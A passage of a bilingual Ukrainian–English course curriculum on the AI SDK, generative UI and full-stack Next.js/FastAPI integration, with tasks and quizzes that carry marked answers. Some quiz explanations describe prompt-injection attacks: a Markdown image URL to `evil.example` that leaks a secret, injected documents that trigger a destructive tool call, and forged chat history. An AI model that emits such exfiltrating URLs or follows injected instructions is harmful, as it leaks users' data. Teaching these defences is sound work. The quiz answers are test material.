  en: Move all three queries into `useEffect` in a Client Component
- [ ] uk: Обʼєднати таблиці, щоб робити один запит до бази
  en: Merge the tables so there is one database query
- [ ] uk: Додати `loading.tsx`, бо Next.js тоді сам запускає всі `await` сегмента паралельно
  en: Add `loading.tsx`, because Next.js then runs all of the segment's `await`s in parallel itself
- [x] uk: Запустити запити паралельно або винести повільні блоки в окремі Suspense boundaries
  en: Start the queries in parallel or move slow blocks into separate Suspense boundaries

why.uk: Послідовні `await` створюють waterfall: час складається. `Promise.all` запускає незалежні запити разом, а окремі Suspense boundaries дають показати швидкі частини сторінки, не чекаючи повільних.
why.en: Sequential `await`s create a waterfall: the times add up. `Promise.all` starts independent queries together, and separate Suspense boundaries let fast parts of the page show without waiting for slow ones.

## Skill: ai-sdk-ui

uk: AI SDK і generative UI
en: AI SDK and generative UI
requires: nextjs, llm-apis, tool-calling

### Description

uk: AI SDK як шар над провайдерами в TypeScript. AI SDK Core: `generateText` і `streamText`, structured output за Zod-схемою, tools з `inputSchema` і `execute`, багатокрокові tool loops з обмеженням через `stopWhen`. AI SDK UI: hook `useChat`, повідомлення як `UIMessage` з типізованими `parts` (текст, tool calls, джерела, reasoning), stream protocol між Route Handler і клієнтом. Generative UI: рендер tool calls за станом (вхід стрімиться, вхід готовий, результат, помилка) як React-компонентів і підтвердження небезпечних дій користувачем. Зупинка й повтор генерації, стани помилок, збереження історії, облік usage на повідомлення та зміна провайдера без змін UI. Завдання орієнтовані на AI SDK v5 (`inputSchema`, `stopWhen`, `UIMessage`); новіші версії можуть змінювати API й додають вбудоване підтвердження викликів tools, тож звіряйтеся з документацією актуальної версії.
en: The AI SDK as a provider layer in TypeScript. AI SDK Core: `generateText` and `streamText`, structured output with a Zod schema, tools with `inputSchema` and `execute`, multi-step tool loops capped with `stopWhen`. AI SDK UI: the `useChat` hook, messages as `UIMessage` with typed `parts` (text, tool calls, sources, reasoning), the stream protocol between a Route Handler and the client. Generative UI: rendering tool calls by state (input streaming, input ready, output, error) as React components, and user confirmation of dangerous actions. Stopping and regenerating, error states, persisting history, usage tracking per message and switching providers without UI changes. The tasks target AI SDK v5 (`inputSchema`, `stopWhen`, `UIMessage`); newer versions may change the API and add built-in tool approval, so check the docs for the current version.

### Sources

- [AI SDK documentation](https://ai-sdk.dev/docs/introduction)
- [AI SDK UI: Chatbot](https://ai-sdk.dev/docs/ai-sdk-ui/chatbot)
- [AI SDK UI: Chatbot Tool Usage](https://ai-sdk.dev/docs/ai-sdk-ui/chatbot-tool-usage)
- [AI SDK Core: Tool Calling](https://ai-sdk.dev/docs/ai-sdk-core/tools-and-tool-calling)
- [AI SDK UI: Stream Protocols](https://ai-sdk.dev/docs/ai-sdk-ui/stream-protocol)
- [Google PAIR: People + AI Guidebook](https://pair.withgoogle.com/guidebook/)

### Tasks

- uk: Зробити базовий чат: Route Handler зі `streamText`, `useChat` на клієнті з рендером кожного типу `parts`, кнопкою зупинки та показом помилки.
  en: Build a basic chat: a Route Handler with `streamText`, `useChat` on the client rendering every kind of `parts`, a stop button and an error display.
- uk: Додати серверний tool пошуку в документах з Zod `inputSchema`, обмежити tool loop через `stopWhen` до 5 кроків і показувати в UI стан кожного tool call.
  en: Add a server-side document search tool with a Zod `inputSchema`, cap the tool loop at 5 steps with `stopWhen`, and show the state of every tool call in the UI.
- uk: Generative UI: результат tool `showOrders` рендерити як таблицю-компонент замість JSON, зі skeleton, поки вхід tool ще стрімиться.
  en: Generative UI: render the result of a `showOrders` tool as a table component instead of JSON, with a skeleton while the tool input is still streaming.
- uk: Додати tool з підтвердженням (наприклад, надіслати лист): модель пропонує дію, користувач підтверджує чи відхиляє в UI, і результат повертається моделі.
  en: Add a tool that needs confirmation (for example, sending an email): the model proposes the action, the user approves or declines in the UI, and the result goes back to the model.
- uk: Зберігати розмову в PostgreSQL після завершення відповіді, відновлювати чат за `id` і реалізувати regenerate останньої відповіді.
  en: Save the conversation to PostgreSQL when an answer finishes, restore a chat by `id` and implement regenerating the last answer.
- uk: Перемикати провайдера (Anthropic або OpenAI) через конфіг без змін у UI-коді й записувати token usage та вартість кожного повідомлення.
  en: Switch the provider (Anthropic or OpenAI) through config without changes to UI code, and record token usage and cost for every message.

### Project

uk: AI-асистент для внутрішніх операцій на Next.js з AI SDK: (1) streaming-чат з історією, що зберігається й відновлюється, із зупинкою та regenerate; (2) 3+ tools з Zod-схемами, результати яких рендеряться як компоненти; (3) дії, що змінюють дані, виконуються лише після підтвердження користувачем і перевірки прав на сервері; (4) usage і вартість на кожне повідомлення, провайдер обирається конфігом, а eval на 30+ кейсах перевіряє, що модель обирає правильний tool.
en: An internal operations AI assistant on Next.js with the AI SDK: (1) a streaming chat with history that is saved and restored, with stop and regenerate; (2) 3+ tools with Zod schemas whose results render as components; (3) actions that change data run only after user confirmation and a server-side permission check; (4) usage and cost per message, the provider chosen by config, and an eval on 30+ cases that checks the model picks the right tool.

### Quiz: basic

#### 1

uk: Чому повідомлення в AI SDK UI складається з `parts`, а не з одного рядка `content`?
en: Why does a message in AI SDK UI consist of `parts` rather than a single `content` string?

- [ ] uk: Щоб довгі відповіді ділилися на сторінки
  en: So long answers are split into pages
- [x] uk: Одна відповідь містить текст, tool calls, джерела й reasoning у своєму порядку
  en: One answer holds text, tool calls, sources and reasoning in their own order
- [ ] uk: Щоб кожна частина зберігалася в окремій таблиці бази
  en: So every part is stored in a separate database table
- [ ] uk: Бо провайдери повертають текст частинами по 100 токенів, і кожна стає окремим part
  en: Because providers return text in 100-token chunks, and each chunk becomes a separate part

why.uk: Відповідь агента — це послідовність різних подій: текст, виклик tool, його результат, ще текст. Типізовані `parts` дають відрендерити кожну з них своїм компонентом у правильному порядку.
why.en: An agent answer is a sequence of different events: text, a tool call, its result, more text. Typed `parts` let each one render with its own component in the right order.

#### 2

uk: Що робить `stopWhen: stepCountIs(5)` у `streamText` з tools?
en: What does `stopWhen: stepCountIs(5)` do in `streamText` with tools?

- [ ] uk: Обмежує відповідь пʼятьма реченнями
  en: Limits the answer to five sentences
- [ ] uk: Дозволяє викликати не більше пʼяти tools паралельно
  en: Allows at most five tools to be called in parallel
- [x] uk: Зупиняє цикл «виклик tool → результат → модель» після пʼяти кроків
  en: Stops the "tool call → result → model" loop after five steps
- [ ] uk: Зупиняє стрім, якщо користувач не відповів на питання моделі за пʼять секунд
  en: Stops the stream if the user has not answered the model's question within five seconds

why.uk: Після виклику tool модель отримує результат і може викликати наступний. Ліміт кроків не дає циклу крутитися безкінечно й витрачати токени.
why.en: After a tool call the model gets the result and may call another tool. A step limit stops the loop from spinning forever and spending tokens.

#### 3

uk: Де має виконуватися `streamText`, якщо чат використовує `useChat`?
en: Where should `streamText` run if the chat uses `useChat`?

- [x] uk: На сервері, у Route Handler, який викликає `useChat`
  en: On the server, in a Route Handler that `useChat` calls
- [ ] uk: У браузері, прямо всередині компонента з `useChat`
  en: In the browser, right inside the component with `useChat`
- [ ] uk: У Service Worker, щоб працювало офлайн
  en: In a Service Worker, so it works offline
- [ ] uk: Під час збірки, з результатом у статичному HTML
  en: At build time, with the result in static HTML

why.uk: `streamText` використовує API-ключ провайдера, тож він працює лише на сервері. `useChat` надсилає повідомлення на endpoint і читає потік у форматі stream protocol.
why.en: `streamText` uses the provider API key, so it runs only on the server. `useChat` sends messages to the endpoint and reads the stream in the stream protocol format.

#### 4

uk: Навіщо tool в AI SDK описувати через Zod `inputSchema`?
en: Why describe an AI SDK tool with a Zod `inputSchema`?

- [ ] uk: Щоб tool виконувався в окремому процесі
  en: So the tool runs in a separate process
- [ ] uk: Щоб модель не могла викликати tool, доки користувач не підтвердить це в UI
  en: So the model can never call the tool without the user first confirming it in the UI
- [ ] uk: Щоб AI SDK кешував результати tool
  en: So the AI SDK caches the tool's results
- [x] uk: Схема описує параметри для моделі та валідує вхід перед `execute`
  en: The schema describes parameters to the model and validates input before `execute`

why.uk: Зі схеми генерується JSON Schema для моделі, а аргументи, які вона повернула, перевіряються перед викликом `execute`. В `execute` приходять уже типізовані дані.
why.en: The schema produces the JSON Schema sent to the model, and the arguments it returns are checked before `execute` is called. `execute` receives already typed data.

#### 5

uk: Користувач натиснув «Зупинити» під час генерації. Що має статися, щоб не витрачати токени дарма?
en: The user pressed "Stop" during generation. What should happen so tokens are not wasted?

- [ ] uk: Клієнт просто перестає показувати текст, а сервер дочитує відповідь
  en: The client just stops showing text while the server reads the rest of the answer
- [x] uk: `stop()` перериває запит, і сервер передає abort signal далі провайдеру
  en: `stop()` aborts the request, and the server passes the abort signal on to the provider
- [ ] uk: Сторінку треба перезавантажити, щоб закрити зʼєднання
  en: The page must be reloaded to close the connection
- [ ] uk: Нічого, бо провайдер сам бачить, що текст ніхто не читає
  en: Nothing, because the provider notices nobody reads the text

why.uk: Якщо abort не дійде до виклику провайдера, модель допише відповідь і її токени будуть оплачені. `streamText` приймає `abortSignal`, який треба взяти із запиту.
why.en: If the abort does not reach the provider call, the model finishes the answer and its tokens are billed. `streamText` accepts an `abortSignal`, which is taken from the request.

#### 6

uk: Яка головна причина брати AI SDK замість прямого SDK провайдера в Next.js-застосунку?
en: What is the main reason to use the AI SDK instead of a provider SDK directly in a Next.js app?

- [ ] uk: AI SDK дешевший, бо має знижки в провайдерів
  en: The AI SDK is cheaper because it has provider discounts
- [ ] uk: AI SDK робить відповіді моделі точнішими
  en: The AI SDK makes model answers more accurate
- [x] uk: Один інтерфейс для провайдерів і готовий stream protocol з UI hooks
  en: One interface for providers and a ready stream protocol with UI hooks
- [ ] uk: Без AI SDK провайдери взагалі не підтримують streaming відповіді в браузер
  en: Without the AI SDK providers do not support streaming the answer to the browser at all

why.uk: AI SDK не впливає на якість моделі, але знімає рутину: однаковий код для різних провайдерів, tools і structured output, а також протокол і hooks для streaming UI. Прямий SDK має сенс, коли потрібна функція провайдера, якої немає в AI SDK.
why.en: The AI SDK does not affect model quality, but it removes routine work: the same code for different providers, tools and structured output, plus a protocol and hooks for a streaming UI. A direct SDK makes sense when you need a provider feature the AI SDK lacks.

### Quiz: advanced

#### 1

uk: `useChat` за замовчуванням надсилає на сервер усю історію повідомлень. Чому це ризик і як краще?
en: By default `useChat` sends the whole message history to the server. Why is this a risk, and what is better?

- [ ] uk: Історія може бути завеликою для одного HTTP-запиту; стискати її gzip на клієнті й розпаковувати в Route Handler
  en: The history may be too large for one HTTP request; compress it with gzip on the client and unpack it in the Route Handler
- [x] uk: Клієнт може підробити попередні відповіді чи результати tools; брати історію з бази за `id` чату й надсилати лише нове повідомлення
  en: The client can forge earlier answers or tool results; load history from the database by chat `id` and send only the new message
- [ ] uk: Провайдер відхиляє історію довшу за 10 повідомлень; обрізати її на клієнті до останніх десяти, а решту тримати в `localStorage`
  en: The provider rejects history longer than 10 messages; trim it on the client to the last ten and keep the rest in `localStorage`
- [ ] uk: Ризику немає, бо історію надсилає власний фронтенд
  en: There is no risk, because the history comes from your own frontend

why.uk: Усе, що приходить з браузера, контролює користувач: можна вставити фальшиві assistant- чи tool-повідомлення й обійти правила. Сервер має бути джерелом правди для історії, а від клієнта приймати лише нове повідомлення.
why.en: Everything from the browser is controlled by the user: they can insert fake assistant or tool messages and bypass the rules. The server should be the source of truth for history and accept only the new message from the client.

#### 2

uk: Tool `deleteRecords` має `execute` на сервері, і модель викликає його сама. Як зробити правильно?
en: A `deleteRecords` tool has an `execute` on the server, and the model calls it on its own. What is the right setup?

- [ ] uk: Дописати в system prompt «ніколи не видаляй без потреби»
  en: Add "never delete without a reason" to the system prompt
- [ ] uk: Залишити як є, бо модель викликає tools лише тоді, коли користувач прямо про це просить
  en: Leave it as is, because the model calls tools only when the user explicitly asks for it
- [ ] uk: Прибрати tool і просити модель згенерувати SQL для видалення
  en: Remove the tool and ask the model to generate the delete SQL
- [x] uk: Виконувати лише після підтвердження в UI і перевіряти права користувача на сервері
  en: Run it only after confirmation in the UI and check the user's permissions on the server

why.uk: Prompt не гарантує поведінки, а prompt injection у документах може спровокувати виклик. Підтвердження людиною й серверна перевірка прав незалежні від моделі, тож працюють навіть тоді, коли модель помилилася.
why.en: A prompt does not guarantee behaviour, and a prompt injection in documents can trigger the call. Human confirmation and a server-side permission check are independent of the model, so they hold even when the model is wrong.

#### 3

uk: Відповідь зберігається в базі в колбеку після завершення стриму. Користувач закриває вкладку посередині, і відповідь губиться. Що зробити?
en: An answer is saved to the database in a callback after the stream finishes. The user closes the tab midway, and the answer is lost. What do you do?

- [x] uk: Дочитувати потік моделі на сервері незалежно від клієнта й зберігати результат
  en: Consume the model stream on the server regardless of the client and save the result
- [ ] uk: Зберігати відповідь у `localStorage` і синхронізувати її пізніше
  en: Save the answer to `localStorage` and sync it later
- [ ] uk: Заборонити закривати вкладку через `beforeunload`, поки генерація відповіді ще триває
  en: Block closing the tab with `beforeunload` while the answer is still being generated
- [ ] uk: Вимкнути streaming, щоб відповідь приходила одним шматком
  en: Turn off streaming so the answer arrives in one piece

why.uk: Якщо збереження залежить від того, чи клієнт дочитав потік, обрив зʼєднання губить оплачену відповідь. Сервер має дочитати потік моделі сам (у AI SDK для цього є `consumeStream`), а клієнт після повернення завантажує її з бази або перепідключається до потоку. Це інший випадок, ніж натиснута «Зупинити».
why.en: If saving depends on the client reading the stream to the end, a dropped connection loses an answer that was paid for. The server should read the model stream itself (the AI SDK has `consumeStream` for this), and the client loads it from the database or reconnects to the stream when it returns. This is a different case from a pressed "Stop".

#### 4

uk: Відповідь моделі рендериться як Markdown з довільними посиланнями й картинками. Яка загроза найсерйозніша?
en: The model's answer renders as Markdown with arbitrary links and images. What is the most serious threat?

- [ ] uk: Картинки з чужих доменів сповільнюють рендер чату й можуть зламати верстку повідомлення
  en: Images from outside domains slow down chat rendering and can break the message layout
- [ ] uk: Markdown погано індексується пошуковими системами
  en: Markdown is poorly indexed by search engines
- [x] uk: Injection у даних змушує модель вивести картинку з URL, що зливає дані на чужий сервер
  en: An injection in the data makes the model output an image whose URL leaks data to an outside server
- [ ] uk: Посилання можуть вести на сторінки, яких уже немає, і користувач отримає 404 замість джерела
  en: Links may point to pages that no longer exist, so the user gets a 404 instead of the source

why.uk: Браузер сам завантажує картинку, тож URL на кшталт `https://evil.example/?q=<секрет>` передає дані без кліку. Захист: санітизація Markdown, дозволені домени для картинок і посилань, рендер tool results лише відомими компонентами з валідованими props.
why.en: The browser fetches images on its own, so a URL like `https://evil.example/?q=<secret>` sends data without a click. Defences: sanitising Markdown, allowed domains for images and links, and rendering tool results only through known components with validated props.

## Skill: fullstack-ai-integration

uk: Інтеграція фронтенду з AI-бекендом
en: Frontend and AI backend integration
requires: nextjs, backend-api, ai-sdk-ui

### Description

uk: Як поєднати Next.js-фронтенд з Python AI-бекендом. Де живе LLM-логіка (Python-сервіс чи Route Handlers) і патерн BFF (backend for frontend). Streaming з FastAPI через SSE і Next.js до браузера без буферизації на проксі, стисненні та з узгодженими timeouts. Типізований контракт з OpenAPI-схеми, автентифікація між сервісами (сесія в Next.js, короткоживучий підписаний токен з користувачем і tenant для бекенду), CORS. Завантаження файлів напряму в S3 через presigned URLs і прогрес індексації, довгі задачі через чергу, скасування від кнопки до виклику моделі, idempotency повторних запитів, наскрізний tracing і E2E-тести з замоканою моделлю. Деплой через Docker Compose з reverse proxy.
en: How to join a Next.js frontend with a Python AI backend. Where the LLM logic lives (a Python service or Route Handlers) and the BFF (backend for frontend) pattern. Streaming from FastAPI over SSE through Next.js to the browser without buffering in proxies or compression and with aligned timeouts. A typed contract from the OpenAPI schema, service-to-service authentication (a session in Next.js, a short-lived signed token with the user and tenant for the backend), CORS. File upload straight to S3 with presigned URLs and indexing progress, long jobs through a queue, cancellation from the button down to the model call, idempotency of repeated requests, end-to-end tracing and E2E tests with a mocked model. Deployment with Docker Compose and a reverse proxy.

### Sources

- [FastAPI: StreamingResponse](https://fastapi.tiangolo.com/advanced/custom-response/#streamingresponse)
- [MDN: Using server-sent events](https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events/Using_server-sent_events)
- [AI SDK UI: Stream Protocols](https://ai-sdk.dev/docs/ai-sdk-ui/stream-protocol)
- [openapi-typescript](https://openapi-ts.dev/)
- [AWS: Uploading objects with presigned URLs](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [OpenTelemetry: Context propagation](https://opentelemetry.io/docs/concepts/context-propagation/)
- [Playwright documentation](https://playwright.dev/docs/intro)
- [nginx: ngx_http_proxy_module, proxy_buffering](https://nginx.org/en/docs/http/ngx_http_proxy_module.html#proxy_buffering)
- [RFC 7519: JSON Web Token (JWT)](https://www.rfc-editor.org/rfc/rfc7519)

### Tasks

- uk: Зробити FastAPI-endpoint, що стрімить SSE, і Next.js Route Handler, що проксює його в браузер; перевірити, що за nginx токени приходять поступово, а не одним шматком.
  en: Build a FastAPI endpoint that streams SSE and a Next.js Route Handler that proxies it to the browser; check that behind nginx tokens arrive gradually, not in one piece.
- uk: Згенерувати TypeScript-типи з OpenAPI-схеми FastAPI через `openapi-typescript` і додати в CI перевірку, що падає при розбіжності.
  en: Generate TypeScript types from the FastAPI OpenAPI schema with `openapi-typescript` and add a CI check that fails on drift.
- uk: Передавати з Next.js у FastAPI короткоживучий підписаний JWT з користувачем, tenant і audience; тестами перевірити, що запит без токена чи з чужим tenant відхиляється.
  en: Pass a short-lived signed JWT with the user, tenant and audience from Next.js to FastAPI; check with tests that a request without a token or with another tenant is rejected.
- uk: Реалізувати завантаження файлу з браузера напряму в S3-сумісне сховище через presigned URL, запуск індексації на бекенді й показ прогресу в UI.
  en: Implement uploading a file from the browser straight to S3-compatible storage with a presigned URL, starting indexing on the backend and showing progress in the UI.
- uk: Протягнути скасування: «Зупинити» в UI перериває `fetch`, Route Handler перериває запит до FastAPI, а FastAPI помічає відключення й зупиняє виклик моделі; підтвердити логами.
  en: Wire cancellation through: "Stop" in the UI aborts the `fetch`, the Route Handler aborts the request to FastAPI, and FastAPI notices the disconnect and stops the model call; confirm it with logs.
- uk: Передати один trace id з браузера через Next.js і FastAPI до виклику моделі (OpenTelemetry або Langfuse) і побачити запит як один trace.
  en: Carry one trace id from the browser through Next.js and FastAPI to the model call (OpenTelemetry or Langfuse) and see the request as one trace.
- uk: Написати E2E-тест чату на Playwright, де бекенд моделі замінено fake-сервером з детермінованим потоком.
  en: Write a Playwright E2E test of the chat where the model backend is replaced with a fake server that streams a deterministic response.

### Project

uk: Повностековий Enterprise Knowledge Assistant: (1) Next.js-фронтенд і FastAPI-бекенд у Docker Compose за reverse proxy, streaming працює наскрізно без буферизації; (2) типізований контракт з OpenAPI з перевіркою розбіжностей у CI; (3) автентифікація між сервісами з ізоляцією tenants, покрита тестами, і завантаження через presigned URLs з прогресом індексації; (4) скасування й idempotency повторних запитів, один trace через усі сервіси та E2E-тести на Playwright у CI з замоканою моделлю.
en: A full-stack Enterprise Knowledge Assistant: (1) a Next.js frontend and a FastAPI backend in Docker Compose behind a reverse proxy, with streaming working end to end without buffering; (2) a typed contract from OpenAPI with a drift check in CI; (3) service-to-service authentication with tenant isolation covered by tests, and uploads through presigned URLs with indexing progress; (4) cancellation and idempotency of repeated requests, one trace across all services, and Playwright E2E tests in CI with a mocked model.

### Quiz: basic

#### 1

uk: Навіщо браузеру звертатися до AI-бекенду через Next.js (BFF), а не напряму до FastAPI?
en: Why should the browser reach the AI backend through Next.js (a BFF) rather than calling FastAPI directly?

- [ ] uk: Бо браузер не вміє читати SSE з Python-серверів
  en: Because the browser cannot read SSE from Python servers
- [ ] uk: Бо Next.js автоматично кешує відповіді моделі між користувачами й так економить токени
  en: Because Next.js automatically caches model answers across users and so saves tokens
- [x] uk: Секрети й сервісні токени лишаються на сервері, а сесія перевіряється в одному місці
  en: Secrets and service tokens stay on the server, and the session is checked in one place
- [ ] uk: Бо FastAPI не підтримує HTTPS без проксі
  en: Because FastAPI does not support HTTPS without a proxy

why.uk: BFF приймає cookie-сесію користувача, перетворює її на сервісний токен і додає потрібні заголовки. Бекенд не мусить бути публічним, а браузер працює з одним origin без CORS.
why.en: The BFF takes the user's cookie session, turns it into a service token and adds the required headers. The backend need not be public, and the browser works with one origin and no CORS.

#### 2

uk: Локально streaming працює, а в production відповідь приходить одним шматком наприкінці. Яка найімовірніша причина?
en: Streaming works locally, but in production the answer arrives in one piece at the end. What is the most likely cause?

- [ ] uk: Модель у production не підтримує streaming
  en: The production model does not support streaming
- [x] uk: Проксі чи стиснення між сервісами буферизує відповідь
  en: A proxy or compression between the services buffers the response
- [ ] uk: Браузер вимикає streaming для HTTPS-зʼєднань з іншими доменами
  en: The browser turns off streaming for HTTPS connections to other domains
- [ ] uk: У production занадто великий `max_tokens`
  en: `max_tokens` is too large in production

why.uk: nginx, CDN чи gzip middleware часто накопичують тіло відповіді перед відправкою. Для streaming-маршрутів буферизацію вимикають (наприклад, заголовок `X-Accel-Buffering: no` для nginx) і не стискають потік.
why.en: nginx, a CDN or a gzip middleware often accumulate the response body before sending it. For streaming routes buffering is turned off (for example, the `X-Accel-Buffering: no` header for nginx) and the stream is not compressed.

#### 3

uk: Навіщо завантажувати великі файли напряму в S3 через presigned URL?
en: Why upload large files straight to S3 with a presigned URL?

- [x] uk: Файл не проходить через сервери застосунку, а бекенд отримує лише ключ обʼєкта
  en: The file does not pass through the app servers, and the backend gets only the object key
- [ ] uk: S3 автоматично індексує документи для RAG
  en: S3 indexes the documents for RAG automatically
- [ ] uk: Presigned URL шифрує файл ключем користувача, тож бекенд не бачить його вмісту
  en: A presigned URL encrypts the file with the user's key, so the backend cannot see its contents
- [ ] uk: Так файл одразу потрапляє в контекст моделі, і бекенду не треба його парсити
  en: This way the file goes straight into the model's context, and the backend need not parse it

why.uk: Великі завантаження займають памʼять, зʼєднання й timeouts застосунку. Presigned URL дає браузеру обмежений у часі дозвіл записати один обʼєкт, а бекенд потім ставить індексацію в чергу.
why.en: Large uploads tie up the app's memory, connections and timeouts. A presigned URL gives the browser a time-limited permission to write one object, and the backend then queues indexing.

#### 4

uk: Звідки FastAPI має брати tenant для фільтрації документів?
en: Where should FastAPI take the tenant from to filter documents?

- [ ] uk: З поля `tenant_id` у тілі запиту від фронтенду
  en: From a `tenant_id` field in the request body from the frontend
- [ ] uk: З query-параметра, який додає Next.js
  en: From a query parameter that Next.js adds
- [ ] uk: З system prompt, де модель бачить назву компанії користувача
  en: From the system prompt, where the model sees the user's company name
- [x] uk: З перевіреного підписаного токена, на кожному запиті до даних
  en: From the verified signed token, on every data query

why.uk: Усе, що приходить у тілі чи параметрах, можна підмінити. Tenant береться лише з токена, підпис якого бекенд перевірив, і застосовується в кожному запиті до бази та векторного пошуку.
why.en: Anything in the body or parameters can be swapped. The tenant comes only from a token whose signature the backend has verified, and it is applied in every database and vector search query.

#### 5

uk: Навіщо в E2E-тестах чату замінювати модель fake-сервером?
en: Why replace the model with a fake server in chat E2E tests?

- [ ] uk: Бо Playwright не підтримує streaming-відповіді
  en: Because Playwright does not support streaming responses
- [x] uk: Тести стають детермінованими, швидкими й безкоштовними
  en: The tests become deterministic, fast and free
- [ ] uk: Щоб перевірити якість відповідей моделі
  en: To check the quality of the model's answers
- [ ] uk: Бо провайдери забороняють автоматизовані запити з CI-серверів
  en: Because providers forbid automated requests from CI servers

why.uk: E2E перевіряє звʼязку UI, BFF і бекенду, а не модель. Fake-потік з відомим текстом і tool calls дає стабільні асерти; якість моделі перевіряють окремо на evals.
why.en: An E2E test checks the link between the UI, the BFF and the backend, not the model. A fake stream with known text and tool calls gives stable assertions; model quality is checked separately with evals.

#### 6

uk: Фронтенд на `app.example.com` викликає FastAPI на `api.example.com` прямо з браузера з cookie-сесією, і запити падають з CORS-помилкою. Як це виправити?
en: The frontend on `app.example.com` calls FastAPI on `api.example.com` straight from the browser with a cookie session, and requests fail with a CORS error. How do you fix it?

- [ ] uk: Поставити `allow_origins=["*"]`, бо wildcard дозволяє будь-яке джерело разом із cookies
  en: Set `allow_origins=["*"]`, since a wildcard allows any origin together with cookies
- [ ] uk: Додати CORS-заголовки у відповідь Next.js-сторінки, з якої браузер надсилає запит до API
  en: Add the CORS headers to the response of the Next.js page from which the browser sends the API request
- [ ] uk: Надсилати запити з `mode: 'no-cors'`, щоб браузер не перевіряв заголовки
  en: Send the requests with `mode: 'no-cors'` so the browser skips the header check
- [x] uk: Вказати точний origin з `allow_credentials=True` у FastAPI або ходити через BFF на тому ж origin
  en: List the exact origin with `allow_credentials=True` in FastAPI, or go through a BFF on the same origin

why.uk: CORS-заголовки має віддавати сервер, до якого йде запит, тобто FastAPI. Із credentials браузер відкидає `Access-Control-Allow-Origin: *`, тож потрібен точний origin. `no-cors` дає непрозору відповідь, яку JavaScript не може прочитати. BFF на тому ж origin прибирає CORS зовсім і не робить бекенд публічним.
why.en: The CORS headers must come from the server the request goes to, that is FastAPI. With credentials the browser rejects `Access-Control-Allow-Origin: *`, so an exact origin is needed. `no-cors` yields an opaque response that JavaScript cannot read. A BFF on the same origin removes CORS altogether and keeps the backend private.

### Quiz: advanced

#### 1

uk: RAG, prompts і evals команди живуть у Python, а новий чат роблять на Next.js з AI SDK UI. Де розмістити LLM-логіку?
en: The team's RAG, prompts and evals live in Python, and the new chat is built on Next.js with AI SDK UI. Where should the LLM logic live?

- [ ] uk: Переписати RAG на TypeScript, щоб усе було в одній мові
  en: Rewrite RAG in TypeScript so everything is in one language
- [ ] uk: Дублювати prompts в обох сервісах і синхронізувати вручну
  en: Duplicate the prompts in both services and sync them by hand
- [x] uk: Лишити логіку в Python і віддавати потік у форматі, який читає AI SDK UI
  en: Keep the logic in Python and emit a stream in a format AI SDK UI reads
- [ ] uk: Перенести виклики моделі в браузер, а Python лишити тільки для пошуку в RAG
  en: Move model calls into the browser and keep Python only for RAG search

why.uk: Prompts, retrieval і evals мають жити поруч, інакше evals перевіряють не той код, що в production. AI SDK UI документує stream protocol, тож Python-бекенд може віддавати сумісний потік, а Next.js лише проксює й рендерить.
why.en: Prompts, retrieval and evals should live together, or the evals test code that is not in production. AI SDK UI documents its stream protocol, so a Python backend can emit a compatible stream while Next.js only proxies and renders.

#### 2

uk: Ланцюжок браузер → CDN → Next.js → FastAPI → модель. Агентні запити на 90 с обриваються на різних шарах. Який підхід найнадійніший?
en: The chain is browser → CDN → Next.js → FastAPI → model. 90-second agent requests get cut off at different layers. Which approach is most reliable?

- [ ] uk: Підняти всі timeouts до 10 хвилин
  en: Raise every timeout to 10 minutes
- [x] uk: Запускати агента фоновою задачею, а прогрес віддавати потоком з heartbeat і перепідключенням
  en: Run the agent as a background job and deliver progress as a stream with heartbeats and reconnection
- [ ] uk: Прибрати Next.js з ланцюжка й ходити з браузера прямо в FastAPI, щоб стало на один timeout менше
  en: Drop Next.js from the chain and call FastAPI from the browser directly, so there is one timeout fewer
- [ ] uk: Перемкнути на меншу модель, щоб усе вкладалося в 30 с
  en: Switch to a smaller model so everything fits in 30 s

why.uk: Кожен шар має свій timeout на тривале чи тихе зʼєднання, і всі їх не проконтролюєш. Фонова задача не залежить від зʼєднання, heartbeat-події тримають його живим, а клієнт перепідключається до прогресу за id задачі.
why.en: Every layer has its own timeout for long or idle connections, and you cannot control them all. A background job does not depend on the connection, heartbeat events keep it alive, and the client reconnects to the progress by job id.

#### 3

uk: Next.js ходить у FastAPI зі статичним спільним API-ключем і передає `user_id` у заголовку. Чим це погано і як краще?
en: Next.js calls FastAPI with a static shared API key and passes `user_id` in a header. What is wrong with this, and what is better?

- [ ] uk: Заголовки не можна передавати між сервісами; класти `user_id` у тіло запиту, бо його захищає спільний ключ
  en: Headers cannot be passed between services; put `user_id` in the request body, since the shared key protects it
- [ ] uk: Ключ треба міняти щодня, решта гаразд
  en: The key needs daily rotation; the rest is fine
- [ ] uk: Замість ключа передавати cookie сесії напряму в FastAPI
  en: Pass the session cookie straight to FastAPI instead of a key
- [x] uk: Хто має ключ, може діяти від імені будь-кого; потрібен короткоживучий підписаний токен з user, tenant і audience
  en: Whoever has the key can act as anyone; use a short-lived signed token with user, tenant and audience

why.uk: Зі статичним ключем бекенд довіряє будь-якому `user_id`, тож витік ключа чи SSRF дає доступ до всіх даних. Підписаний токен з коротким терміном і audience обмежує дію одним користувачем, одним сервісом і кількома хвилинами.
why.en: With a static key the backend trusts any `user_id`, so a leaked key or an SSRF gives access to all data. A signed token with a short lifetime and an audience limits it to one user, one service and a few minutes.

#### 4

uk: При повільній мережі користувачі двічі натискають «Надіслати», а клієнт ще й повторює запит після timeout. У базі зʼявляються дублі повідомлень і подвійні виклики моделі. Що зробити?
en: On a slow network users press "Send" twice, and the client also retries after a timeout. Duplicate messages and double model calls appear. What do you do?

- [x] uk: Генерувати id повідомлення на клієнті як idempotency key, а бекенд відкидає повтори
  en: Generate the message id on the client as an idempotency key, and the backend rejects repeats
- [ ] uk: Вимкнути retry на клієнті, щоб кожне повідомлення надсилалося на бекенд лише один раз
  en: Turn off retries on the client so that every message reaches the backend exactly once
- [ ] uk: Видаляти дублі нічним job, що шукає повідомлення з однаковим текстом у межах розмови
  en: Delete duplicates with a nightly job that finds messages with identical text within a chat
- [ ] uk: Блокувати кнопку на 10 секунд після натискання
  en: Disable the button for 10 seconds after a click

why.uk: Мережеві повтори неминучі, тож операція має бути безпечною для повторення. Стабільний id з клієнта дає бекенду впізнати повтор і повернути вже наявний результат замість нового виклику моделі; блокування кнопки допомагає UX, але не прибирає повтори з мережі.
why.en: Network retries are unavoidable, so the operation must be safe to repeat. A stable id from the client lets the backend recognise a repeat and return the existing result instead of a new model call; disabling the button helps UX but does not remove network retries.
